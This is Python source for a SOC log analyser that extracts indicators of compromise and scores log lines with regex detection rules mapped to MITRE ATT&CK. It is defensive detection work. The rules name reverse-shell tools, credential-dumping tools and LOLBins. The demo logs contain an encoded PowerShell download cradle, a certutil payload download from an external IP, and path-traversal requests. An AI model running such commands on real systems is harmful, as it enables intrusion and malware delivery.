"""
Raw Log Parser, IOC Extractor, MITRE ATT&CK Mapper & Burst Correlation Engine
for GEN SOC ANALYST.

Supports pasted raw logs or uploaded .log/.txt/.json/.jsonl files:
- Auto-detects JSON events, SSH/Syslog, Web Access (Nginx/Apache), Firewall KV, and generic text.
- Extracts real IOCs (Public/Private IPv4, URLs, SHA256/MD5 hashes, ports, users, hosts).
- Scores deterministic SOC detection rules + burst correlation (no fake ML claims).
"""

import hashlib
import ipaddress
import json
import re
from datetime import datetime, timezone
import pandas as pd

IPV4_RE = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
URL_RE = re.compile(r"https?://[^\s\"'<>]+", re.IGNORECASE)
SHA256_RE = re.compile(r"\b[a-fA-F0-9]{64}\b")
MD5_RE = re.compile(r"\b[a-fA-F0-9]{32}\b")
PORT_RE = re.compile(r"(?:\bport\s+|\bDPT=|\bSPT=|:)(\d{1,5})\b", re.IGNORECASE)
SSH_USER_RE = re.compile(r"for\s+(?:invalid\s+user\s+)?([A-Za-z0-9_.-]+)\s+from\s+", re.IGNORECASE)
KV_USER_RE = re.compile(r"(?:\buser=|\bAccount=)[\"']?([A-Za-z0-9_\\.-]+)[\"']?", re.IGNORECASE)
KV_HOST_RE = re.compile(r"(?:\bhost=|\bComputer=)[\"']?([A-Za-z0-9_.-]+)[\"']?", re.IGNORECASE)
SYSLOG_HOST_RE = re.compile(r"^[A-Z][a-z]{2}\s+\d+\s+\d{2}:\d{2}:\d{2}\s+([A-Za-z0-9_.-]+)\s+")

SUSPICIOUS_PORTS = {"4444", "1337", "31337", "9001", "5555", "6666"}

DETECTION_RULES = [
    {
        "name": "Encoded / Obfuscated PowerShell",
        "pattern": re.compile(r"(powershell.*(-enc|-encodedcommand|frombase64string|downloadstring|\biex\b))", re.IGNORECASE),
        "weight": 45,
        "category": "Execution",
        "mitre": "T1059.001",
    },
    {
        "name": "Credential Dumping / LSASS Access",
        "pattern": re.compile(r"(mimikatz|sekurlsa|lsass|procdump|/etc/shadow|eventid[\"':\s]+4672)", re.IGNORECASE),
        "weight": 45,
        "category": "CredentialAccess",
        "mitre": "T1003",
    },
    {
        "name": "Reverse Shell / C2 Channel Indicator",
        "pattern": re.compile(r"(\bnc\s+-e\b|/dev/tcp/|tcpclient|reverse.?shell)", re.IGNORECASE),
        "weight": 45,
        "category": "CommandAndControl",
        "mitre": "T1071",
    },
    {
        "name": "Web Exploit / Path Traversal / SQLi / Scanner",
        "pattern": re.compile(r"(\.\./\.\./|/etc/passwd|union\s+select|sqlmap|nikto|nessus|<script>)", re.IGNORECASE),
        "weight": 40,
        "category": "Exploit",
        "mitre": "T1190",
    },
    {
        "name": "Living-off-the-Land Binary (LOLBin) Abuse",
        "pattern": re.compile(r"(certutil\s+-urlcache|bitsadmin|mshta\b|rundll32|regsvr32|wmic\s+process)", re.IGNORECASE),
        "weight": 35,
        "category": "DefenseEvasion",
        "mitre": "T1218",
    },
    {
        "name": "Authentication Failure / Brute-Force Attempt",
        "pattern": re.compile(r"(failed password|invalid user|authentication failure|4625|unauthorized|401\s+\d+|403\s+\d+)", re.IGNORECASE),
        "weight": 25,
        "category": "CredentialAccess",
        "mitre": "T1110",
    },
    {
        "name": "Firewall / Network Drop or Block",
        "pattern": re.compile(r"(action=deny|action=drop|blocked\s+connection)", re.IGNORECASE),
        "weight": 15,
        "category": "InitialAccess",
        "mitre": "T1133",
    },
]

MITRE_TACTIC_MAP = {
    "T1059.001": ("Execution", "PowerShell"),
    "T1003": ("Credential Access", "OS Credential Dumping"),
    "T1071": ("Command & Control", "Application Layer Protocol"),
    "T1190": ("Initial Access", "Exploit Public-Facing App"),
    "T1218": ("Defense Evasion", "System Binary Proxy Execution"),
    "T1110": ("Credential Access", "Brute Force"),
    "T1133": ("Initial Access", "External Remote Services"),
}

DEMO_RAW_LOG_SCENARIOS = {
    "SSH Brute-Force + Web Scanner": """Dec 26 12:10:01 prod-web-01 sshd[4412]: Failed password for invalid user admin from 185.220.101.42 port 54312 ssh2
Dec 26 12:10:04 prod-web-01 sshd[4412]: Failed password for invalid user root from 185.220.101.42 port 54318 ssh2
Dec 26 12:10:07 prod-web-01 sshd[4412]: Failed password for invalid user oracle from 185.220.101.42 port 54325 ssh2
Dec 26 12:10:11 prod-web-01 sshd[4412]: Failed password for ubuntu from 185.220.101.42 port 54331 ssh2
45.155.205.9 - - [26/Dec/2026:12:11:02 +0000] "GET /../../etc/passwd HTTP/1.1" 403 192 "-" "sqlmap/1.7"
10.0.1.25 - - [26/Dec/2026:12:11:15 +0000] "GET /healthz HTTP/1.1" 200 48 "-" "kube-probe/1.28\"""",
    "Encoded PowerShell + C2 Port": """{"Timestamp":"2026-12-26T12:12:00Z","EventID":4688,"Host":"FIN-WS-04","User":"CORP\\\\jdoe","CommandLine":"powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"}
SRC=10.0.4.15 DST=198.51.100.77 PROTO=TCP DPT=4444 ACTION=ALLOW HOST=FIN-WS-04
{"Timestamp":"2026-12-26T12:13:10Z","EventID":4672,"Host":"FIN-WS-04","User":"CORP\\\\jdoe","Process":"lsass.exe","Action":"Special privileges assigned"}""",
    "LOLBin Download + Firewall Drop": """{"Timestamp":"2026-12-26T12:18:22Z","EventID":4688,"Host":"HR-LAPTOP-12","User":"CORP\\\\mali","CommandLine":"certutil -urlcache -split -f http://91.214.124.88/stage2.exe C:\\\\Temp\\\\upd.exe"}
SRC=91.214.124.88 DST=10.0.8.40 PROTO=TCP DPT=3389 ACTION=DROP HOST=EDGE-FW-01
SRC=10.0.8.40 DST=172.16.0.5 PROTO=TCP DPT=443 ACTION=ALLOW HOST=HR-LAPTOP-12""",
}


def _classify_ip(ip_str):
    try:
        ip_obj = ipaddress.ip_address(ip_str)
        if ip_obj.is_private or ip_obj.is_loopback:
            return "Private"
        return "Public"
    except ValueError:
        return "Invalid"


def _detect_log_format(line, parsed_json=None):
    if parsed_json is not None:
        return "JSON_EVENT"
    low = line.lower()
    if "sshd" in low or "failed password" in low or "invalid user" in low:
        return "SSH_SYSLOG"
    if '"get ' in low or '"post ' in low or "http/1." in low:
        return "WEB_ACCESS"
    if "src=" in low and "dst=" in low:
        return "FIREWALL_KV"
    return "GENERIC_LOG"


def _extract_iocs(line, parsed_json=None):
    """Extract IPs, URLs, hashes, ports, user, and host from one log line."""
    raw_ips = [ip for ip in IPV4_RE.findall(line) if _classify_ip(ip) != "Invalid"]
    public_ips = [ip for ip in raw_ips if _classify_ip(ip) == "Public"]
    private_ips = [ip for ip in raw_ips if _classify_ip(ip) == "Private"]

    urls = URL_RE.findall(line)
    sha256s = SHA256_RE.findall(line)
    md5s = [h for h in MD5_RE.findall(line) if h not in sha256s]
    ports = [p for p in PORT_RE.findall(line) if 1 <= int(p) <= 65535]

    user = ""
    host = ""
    timestamp = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

    if isinstance(parsed_json, dict):
        user = str(parsed_json.get("User") or parsed_json.get("Account") or parsed_json.get("user") or "")
        host = str(parsed_json.get("Host") or parsed_json.get("Computer") or parsed_json.get("host") or "")
        if parsed_json.get("Timestamp"):
            timestamp = str(parsed_json.get("Timestamp"))

    if not user:
        m_ssh = SSH_USER_RE.search(line)
        m_kv = KV_USER_RE.search(line)
        user = m_ssh.group(1) if m_ssh else (m_kv.group(1) if m_kv else "")

    if not host:
        m_host = KV_HOST_RE.search(line)
        m_sys = SYSLOG_HOST_RE.match(line)
        host = m_host.group(1) if m_host else (m_sys.group(1) if m_sys else "")

    return {
        "timestamp": timestamp,
        "all_ips": list(dict.fromkeys(raw_ips)),
        "public_ips": list(dict.fromkeys(public_ips)),
        "private_ips": list(dict.fromkeys(private_ips)),
        "urls": list(dict.fromkeys(urls)),
        "hashes": list(dict.fromkeys(sha256s + md5s)),
        "ports": list(dict.fromkeys(ports)),
        "user": user,
        "host": host,
    }


def _deterministic_incident_id(group_key):
    """Map an IP/Host correlation key to a deterministic positive integer IncidentId."""
    digest = hashlib.sha1(group_key.encode("utf-8")).hexdigest()[:8]
    return int(digest, 16) % 900_000 + 100_000


def analyze_raw_logs(raw_text, source_name="raw_paste"):
    """
    Parse raw log lines (JSON, Syslog/SSH, Web, Firewall, or generic text),
    extract IOCs, apply MITRE detection rules + burst correlation, and return
    a structured DataFrame ready for UI display and SQLite persistence.
    """
    lines = [ln.strip() for ln in str(raw_text).splitlines() if ln.strip()]
    if not lines:
        return pd.DataFrame()

    records = []
    ip_burst_counts = {}

    # Pass 1: parse each line and count per-IP events for burst correlation
    parsed_items = []
    for idx, line in enumerate(lines, start=1):
        parsed_json = None
        if line.startswith("{") and line.endswith("}"):
            try:
                parsed_json = json.loads(line)
            except json.JSONDecodeError:
                parsed_json = None

        fmt = _detect_log_format(line, parsed_json)
        iocs = _extract_iocs(line, parsed_json)

        primary_ip = iocs["public_ips"][0] if iocs["public_ips"] else (
            iocs["private_ips"][0] if iocs["private_ips"] else ""
        )
        group_key = primary_ip or iocs["host"] or f"UNGROUPED_{source_name}"

        if primary_ip:
            ip_burst_counts[primary_ip] = ip_burst_counts.get(primary_ip, 0) + 1

        parsed_items.append((idx, line, fmt, iocs, primary_ip, group_key))

    # Pass 2: score rules + burst correlation
    for idx, line, fmt, iocs, primary_ip, group_key in parsed_items:
        score = 0
        triggered_rules = []
        mitre_tags = []
        categories = []

        for rule in DETECTION_RULES:
            if rule["pattern"].search(line):
                score += rule["weight"]
                triggered_rules.append(f"{rule['name']} (+{rule['weight']})")
                mitre_tags.append(rule["mitre"])
                categories.append(rule["category"])

        # Suspicious C2 ports check
        bad_ports = [p for p in iocs["ports"] if p in SUSPICIOUS_PORTS]
        if bad_ports:
            score += 40
            triggered_rules.append(f"Suspicious C2 Port {','.join(bad_ports)} (+40)")
            mitre_tags.append("T1071")
            categories.append("CommandAndControl")

        # Public external IP signal
        if iocs["public_ips"]:
            score += 10
            triggered_rules.append(f"External Public IP {', '.join(iocs['public_ips'])} (+10)")

        # Burst correlation (3+ events from same IP in batch)
        burst_n = ip_burst_counts.get(primary_ip, 0)
        if primary_ip and burst_n >= 3 and triggered_rules:
            score += 25
            triggered_rules.append(f"Burst Activity: {burst_n} events from {primary_ip} (+25)")

        score = min(100, score)

        if score >= 60:
            pred_grade = "TruePositive"
            priority = "High"
            needs_review = False
        elif score >= 25:
            pred_grade = "BenignPositive"
            priority = "Medium"
            needs_review = True  # Ambiguous medium-score raw log -> analyst review
        else:
            pred_grade = "FalsePositive"
            priority = "Low"
            needs_review = False

        confidence = round(max(0.51, min(0.99, score / 100.0 if score >= 50 else 1.0 - score / 100.0)), 4)
        prob_tp = round(score / 100.0, 4)
        prob_bp = round(0.25 if 25 <= score < 60 else 0.10, 4)
        prob_fp = round(max(0.0, 1.0 - prob_tp - prob_bp), 4)

        ioc_summary_parts = []
        if iocs["public_ips"]:
            ioc_summary_parts.append("PublicIP:" + ",".join(iocs["public_ips"]))
        if iocs["private_ips"]:
            ioc_summary_parts.append("PrivateIP:" + ",".join(iocs["private_ips"]))
        if iocs["user"]:
            ioc_summary_parts.append("User:" + iocs["user"])
        if iocs["host"]:
            ioc_summary_parts.append("Host:" + iocs["host"])
        if iocs["urls"]:
            ioc_summary_parts.append("URL:" + ",".join(iocs["urls"]))
        if iocs["hashes"]:
            ioc_summary_parts.append("Hash:" + ",".join(iocs["hashes"]))

        records.append({
            "OrgId": 999,
            "IncidentId": _deterministic_incident_id(group_key),
            "AlertId": f"RAW-{idx:04d}",
            "Timestamp": iocs["timestamp"],
            "Category": categories[0] if categories else "NormalActivity",
            "EntityType": "Ip" if primary_ip else ("Machine" if iocs["host"] else "GenericEntity"),
            "EvidenceRole": "Impacted",
            "DetectorId": 0,
            "MitreTechniques": ";".join(dict.fromkeys(mitre_tags)),
            "PredictedGrade": pred_grade,
            "Confidence": confidence,
            "NeedsReview": needs_review,
            "Priority": "Needs Review" if needs_review else priority,
            "Prob_TruePositive": prob_tp,
            "Prob_BenignPositive": prob_bp,
            "Prob_FalsePositive": prob_fp,
            "LogFormat": fmt,
            "CorrelationKey": group_key,
            "ExtractedIOCs": " | ".join(ioc_summary_parts) if ioc_summary_parts else "None",
            "RuleReasons": " ; ".join(triggered_rules) if triggered_rules else "No threat signatures matched (baseline traffic)",
            "RawLog": line,
            "SourceType": "RAW_LOG",
        })

    return pd.DataFrame(records)
